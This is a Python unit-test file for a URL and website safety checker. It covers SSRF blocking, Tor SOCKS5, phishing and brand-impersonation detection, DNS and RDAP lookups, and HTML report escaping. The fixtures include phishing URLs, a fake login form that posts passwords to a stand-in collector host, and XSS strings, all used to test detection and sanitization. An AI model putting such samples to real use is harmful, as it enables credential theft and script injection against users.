#!/usr/bin/env python3
"""Offline unit tests for website_safety_checker.py v2.3.0 & urlcheck_gui.py."""

from __future__ import annotations

import contextlib
from datetime import timedelta
import io
import ipaddress
import json
from pathlib import Path
import socket
import struct
import tempfile
from types import SimpleNamespace
import unittest
from unittest import mock

import urlcheck_gui as gui
import website_safety_checker as wsc


def _make_ssl_mocks(not_after_str: str):
    fake_cert = {
        "issuer": ((("organizationName", "Test CA"),),),
        "notAfter": not_after_str,
    }
    fake_ssock = mock.MagicMock()
    fake_ssock.getpeercert.return_value = fake_cert
    fake_ssock.__enter__.return_value = fake_ssock

    fake_sock = mock.MagicMock()
    fake_sock.__enter__.return_value = fake_sock

    fake_ctx = mock.MagicMock()
    fake_ctx.wrap_socket.return_value = fake_ssock
    return fake_sock, fake_ctx


def _empty_reg_info():
    return {
        "source": None,
        "creation_date": None,
        "expiration_date": None,
        "registrar": None,
        "age_days": None,
        "note": "Skipped in test",
    }


class TestURLDomainAndSharedHosting(unittest.TestCase):
    def test_defaults_and_hygiene(self) -> None:
        url, defaulted = wsc.normalize_url("example.com")
        self.assertEqual(url, "https://example.com")
        self.assertTrue(defaulted)
        for bad in ("   ", "//example.com", "ftp://example.com", r"https://a\@b.com", "https://a b.com"):
            with self.subTest(bad=bad):
                with self.assertRaises(ValueError):
                    wsc.normalize_url(bad)

    def test_extract_and_defang(self) -> None:
        sms = "Alert: verify at hxxps://xn--pypal-4ve[.]tk/login?id=4 now."
        self.assertEqual(wsc.extract_url_from_text(sms), "https://xn--pypal-4ve.tk/login?id=4")
        defanged = wsc.defang_text("Detected xn--pypal-4ve.tk -> p\u0430ypal.tk (31.3 years).")
        self.assertIn("xn--pypal-4ve[.]tk", defanged)
        self.assertIn("p\u0430ypal[.]tk", defanged)
        self.assertIn("31.3 years", defanged)

    def test_shared_hosting_detection(self) -> None:
        eff, base, plat, is_shared = wsc.analyze_domain_info("https://stealthbrowser-preview.netlify.app/#top")
        self.assertTrue(is_shared)
        self.assertEqual(plat, "netlify.app")
        self.assertEqual(base, "netlify.app")
        self.assertEqual(eff, "stealthbrowser-preview.netlify.app")

        eff_root, base_root, plat_root, is_shared_root = wsc.analyze_domain_info("https://netlify.app/")
        self.assertFalse(is_shared_root)
        self.assertIsNone(plat_root)
        self.assertEqual(eff_root, "netlify.app")
        self.assertEqual(base_root, "netlify.app")

    def test_shared_hosting_caps_score_below_100(self) -> None:
        res = wsc.CheckResult(
            input_url="https://demo-app.netlify.app",
            normalized_url="https://demo-app.netlify.app",
            scheme_defaulted=False,
            final_url="https://demo-app.netlify.app",
            domain="demo-app.netlify.app",
            base_domain="netlify.app",
            shared_hosting_platform="netlify.app",
            is_shared_hosting=True,
            http_status=200,
            http_reason="OK",
            security_headers={k: "1" for k in wsc.REQUIRED_SECURITY_HEADERS},
            ssl_valid=True,
            ssl_status="valid",
            ssl_message="Expires in 90 days (issued by DigiCert Inc).",
            domain_age_days=2000,
            dns_checks={"available": True, "spf": "v=spf1 -all", "dmarc": "v=DMARC1", "caa": [], "mx": [], "mx_null": False},
        )
        score, verdict, advice, reasons, cap = wsc.calculate_score_and_verdict(res, [])
        self.assertEqual(score, wsc.SHARED_HOST_SCORE_CAP)
        self.assertEqual(verdict, "LOW RISK")
        self.assertIsNotNone(cap)
        self.assertIn("shared platform", advice.lower())
        self.assertTrue(any("hosting provider" in r for r in reasons))

    def test_partial_check_caps_score_at_92(self) -> None:
        res = wsc.CheckResult(
            input_url="https://example.com",
            normalized_url="https://example.com",
            scheme_defaulted=False,
            final_url="https://example.com",
            domain="example.com",
            base_domain="example.com",
            http_status=200,
            http_reason="OK",
            security_headers={k: "1" for k in wsc.REQUIRED_SECURITY_HEADERS},
            ssl_valid=True,
            ssl_status="valid",
            ssl_message="Expires in 90 days (issued by SSL Corp).",
            domain_age_days=None,
            domain_age_note="RDAP timed out.",
            dns_checks={"available": False},
        )
        score, verdict, _adv, _reasons, cap = wsc.calculate_score_and_verdict(res, [])
        self.assertEqual(score, wsc.PARTIAL_CHECK_SCORE_CAP)
        self.assertEqual(verdict, "LOW RISK")
        self.assertIsNotNone(cap)


class TestSSRFAndTorSOCKS5(unittest.TestCase):
    def test_blocks_non_public_ips_and_allows_public(self) -> None:
        for addr in ("127.0.0.1", "10.0.0.1", "100.64.0.1", "169.254.169.254", "::1", "::ffff:127.0.0.1", "224.0.0.1"):
            with self.subTest(blocked=addr):
                self.assertTrue(wsc._is_disallowed_ip(ipaddress.ip_address(addr)))
        for addr in ("93.184.216.34", "1.1.1.1", "::ffff:93.184.216.34"):
            with self.subTest(allowed=addr):
                self.assertFalse(wsc._is_disallowed_ip(ipaddress.ip_address(addr)))

    def test_dns_rebinding_single_resolution(self) -> None:
        dns_answers = [
            [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 443))],
            [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", 443))],
        ]
        with mock.patch.object(
            wsc.socket, "getaddrinfo", side_effect=dns_answers
        ) as mock_gai, mock.patch.object(
            wsc, "_pinned_http_request", return_value=(200, "OK", {"content-type": "text/html"}, b"<html></html>")
        ) as mock_req:
            info = wsc.fetch_redirects_and_headers("https://rebind.example")

        self.assertFalse(info["ssrf_blocked"])
        self.assertEqual(mock_gai.call_count, 1)
        self.assertEqual(mock_req.call_args.kwargs["pinned_ip"], "93.184.216.34")

    def test_tor_socks5_uses_remote_dns_atyp_03(self) -> None:
        sent = bytearray()
        fake_sock = mock.MagicMock()
        fake_sock.sendall.side_effect = lambda data: sent.extend(data)
        reply_stream = b"\x05\x00" + b"\x05\x00\x00\x01\x00\x00\x00\x00\x00\x00"
        pos = {"i": 0}

        def _fake_recv(n):
            chunk = reply_stream[pos["i"] : pos["i"] + n]
            pos["i"] += n
            return chunk

        fake_sock.recv.side_effect = _fake_recv
        with mock.patch.object(wsc.socket, "create_connection", return_value=fake_sock):
            out_sock = wsc._socks5_connect("127.0.0.1", 9050, "example.com", 443, timeout=5)

        self.assertIs(out_sock, fake_sock)
        expected = b"\x05\x01\x00" + b"\x05\x01\x00\x03" + bytes([len("example.com")]) + b"example.com" + struct.pack("!H", 443)
        self.assertEqual(bytes(sent), expected)

    def test_tor_mode_fails_closed_and_skips_local_dns(self) -> None:
        with mock.patch.object(wsc, "probe_tor_proxy", return_value=None):
            with self.assertRaises(RuntimeError):
                wsc.analyze_url("https://example.com", tor_enabled=True)

        with mock.patch.object(wsc.socket, "getaddrinfo") as mock_gai:
            ok, _err, pinned = wsc.resolve_and_validate_destination("example.com", remote_dns=True)
        self.assertTrue(ok)
        self.assertEqual(pinned, "example.com")
        self.assertEqual(mock_gai.call_count, 0)

        dns_res = wsc.check_dns_trust("example.com", tor_enabled=True)
        self.assertFalse(dns_res["available"])
        self.assertIn("Tor", dns_res["note"])


class TestBrandAndHTMLInspection(unittest.TestCase):
    def test_brand_impersonation_incl_shared_hosts(self) -> None:
        cases = (
            ("http://xn--pypal-4ve.tk/login", "paypal"),
            ("https://paypal-login.netlify.app/verify", "paypal"),
            ("https://github-login.github.io/", "github"),
            ("https://arnazon.com/orders", "amazon"),
            ("https://paypall.com/account", "paypal"),
        )
        for url, brand in cases:
            with self.subTest(url=url):
                hit = wsc.detect_brand_impersonation(url)
                self.assertIsNotNone(hit)
                self.assertEqual(hit[0], brand)

        for safe in ("https://www.paypal.com/signin", "https://stealthbrowser-preview.netlify.app/", "https://apply.com/"):
            with self.subTest(safe=safe):
                self.assertIsNone(wsc.detect_brand_impersonation(safe))

    def test_html_detects_http_password_cross_domain_form_and_title_spoof(self) -> None:
        html_doc = (
            b"<html><head><title>PayPal: Log in to your account</title>"
            b"<meta http-equiv='refresh' content='5;url=http://198.51.100.9/next'></head>"
            b"<body><form action='https://evil-collector.xyz/post'>"
            b"<input type='password' name='pw'></form></body></html>"
        )
        findings, brand = wsc.analyze_html_content(
            "http://safe-looking.example/login",
            html_doc,
            content_type="text/html; charset=utf-8",
        )
        msgs = [m for m, _ in findings]
        self.assertEqual(brand, "paypal")
        self.assertTrue(any("password input field over unencrypted HTTP" in m for m in msgs))
        self.assertTrue(any("different domain (evil-collector.xyz)" in m for m in msgs))
        self.assertTrue(any("title references 'paypal'" in m for m in msgs))
        self.assertTrue(any("meta-refresh" in m for m in msgs))

    def test_html_benign_https_same_domain_login_no_false_positive(self) -> None:
        html_doc = b"<html><head><title>My Bakery Sign In</title></head><body><form action='/auth'><input type='password'></form></body></html>"
        findings, brand = wsc.analyze_html_content(
            "https://mybakery.com/login",
            html_doc,
            content_type="text/html",
            is_shared_hosting=False,
            domain_age_days=1200,
        )
        self.assertEqual(findings, [])
        self.assertIsNone(brand)


class TestRDAPWhoisDNSAndGUI(unittest.TestCase):
    def test_iana_rdap_bootstrap_cache_and_longest_match(self) -> None:
        sample = {
            "version": "1.0",
            "services": [
                [["com", "net"], ["https://rdap.verisign.com/com/v1/"]],
                [["ai"], ["https://rdap.identitydigital.services/rdap/"]],
            ],
        }
        with tempfile.TemporaryDirectory() as tmp:
            cache_file = Path(tmp) / "rdap_dns.json"
            with mock.patch.object(wsc, "_fetch_rdap_json", return_value=(sample, None)) as mock_fetch:
                mapping = wsc._load_rdap_bootstrap(cache_path=cache_file, allow_fetch=True)
            self.assertEqual(mock_fetch.call_count, 1)
            self.assertEqual(
                wsc._find_authoritative_rdap_url("example.com", mapping),
                "https://rdap.verisign.com/com/v1/domain/example.com",
            )
            # Second call reads fresh local cache with zero HTTP fetches
            with mock.patch.object(wsc, "_fetch_rdap_json") as mock_fetch2:
                mapping2 = wsc._load_rdap_bootstrap(cache_path=cache_file, allow_fetch=True)
            self.assertEqual(mock_fetch2.call_count, 0)
            self.assertEqual(mapping2["ai"], "https://rdap.identitydigital.services/rdap")

    def test_whois_stdout_stderr_is_silenced(self) -> None:
        def _noisy_whois(_domain):
            print("Error trying to connect to socket: closing socket - [Errno -2]")
            return SimpleNamespace(creation_date=None, expiration_date=None, registrar=None)

        out_buf = io.StringIO()
        with tempfile.TemporaryDirectory() as tmp:
            cache_file = Path(tmp) / "rdap_dns.json"
            with mock.patch.object(wsc, "_fetch_rdap_json", return_value=(None, "RDAP timeout.")), \
                 mock.patch.object(wsc, "python_whois", SimpleNamespace(whois=_noisy_whois)), \
                 contextlib.redirect_stdout(out_buf), \
                 contextlib.redirect_stderr(out_buf):
                info = wsc.lookup_domain_registration("netlify.app", rdap_cache_path=cache_file)

        self.assertEqual(out_buf.getvalue(), "")
        self.assertIn("WHOIS fallback", info["note"] or "")

    def test_dns_detects_null_mx_and_split_txt(self) -> None:
        class _FakeTxt:
            def __init__(self, strings):
                self.strings = strings

        class _FakeResolver:
            def resolve(self, qname, rdtype):
                if rdtype == "MX":
                    return ["0 ."]
                if rdtype == "TXT" and qname == "example.com":
                    return [_FakeTxt([b"v=spf1 ", b"-all"])]
                return []

        fake_dns = SimpleNamespace(resolver=SimpleNamespace(Resolver=_FakeResolver))
        with mock.patch.object(wsc, "dns", fake_dns):
            res = wsc.check_dns_trust("example.com")
        self.assertTrue(res["mx_null"])
        self.assertEqual(res["spf"], "v=spf1 -all")

    def test_sponsor_config_sanitizes_bad_urls(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            bad_cfg = Path(tmp) / "sponsor_config.json"
            bad_cfg.write_text(json.dumps({"enabled": True, "url": "javascript:alert(1)"}), encoding="utf-8")
            loaded = gui.load_sponsor_config(bad_cfg)
            self.assertEqual(loaded["url"], "")

            good_cfg = Path(tmp) / "sponsor_ok.json"
            good_cfg.write_text(json.dumps({"enabled": True, "headline": "Acme VPN", "url": "https://example.com"}), encoding="utf-8")
            loaded_ok = gui.load_sponsor_config(good_cfg)
            self.assertEqual(loaded_ok["url"], "https://example.com")
            self.assertEqual(loaded_ok["headline"], "Acme VPN")

    def test_html_report_escapes_and_adds_recovery_on_high_risk(self) -> None:
        res = wsc.CheckResult(
            input_url="https://bad.example/<script>alert(1)</script>",
            normalized_url="https://bad.example/",
            scheme_defaulted=False,
            final_url="https://bad.example/",
            domain="bad.example",
            score=20,
            verdict="HIGH RISK",
            recommendation="Avoid opening.",
            reasons=["Bad <img src=x onerror=alert(1)>"],
            dns_checks={"available": False},
        )
        doc = wsc.render_html_report([(None, res)])
        self.assertNotIn("<script>alert(1)</script>", doc)
        self.assertIn("Already clicked it?", doc)

    def test_cert_expiry_thresholds(self) -> None:
        soon = (wsc.utc_now() + timedelta(hours=4)).strftime("%b %d %H:%M:%S %Y GMT")
        fake_sock, fake_ctx = _make_ssl_mocks(soon)
        with mock.patch.object(wsc, "resolve_and_validate_destination", return_value=(True, None, "93.184.216.34")), \
             mock.patch.object(wsc.socket, "create_connection", return_value=fake_sock), \
             mock.patch.object(wsc.ssl, "create_default_context", return_value=fake_ctx):
            valid, _msg, _issuer, days, status = wsc.check_ssl_certificate("https://example.com")
        self.assertTrue(valid)
        self.assertEqual(status, "expiring_soon")
        self.assertEqual(days, 0)

    def test_offline_and_ssrf_cli(self) -> None:
        blocked = wsc.analyze_url("http://100.64.0.1/admin")
        self.assertTrue(blocked.ssrf_blocked)
        self.assertEqual(blocked.score, 0)
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            rc = wsc.main(["--offline", "--extract", "--json", "Alert: hxxps://xn--pypal-4ve[.]tk/login"])
        self.assertEqual(rc, 0)
        payload = json.loads(buf.getvalue())
        self.assertEqual(payload["brand_impersonation"], "paypal")


if __name__ == "__main__":
    unittest.main(verbosity=2)
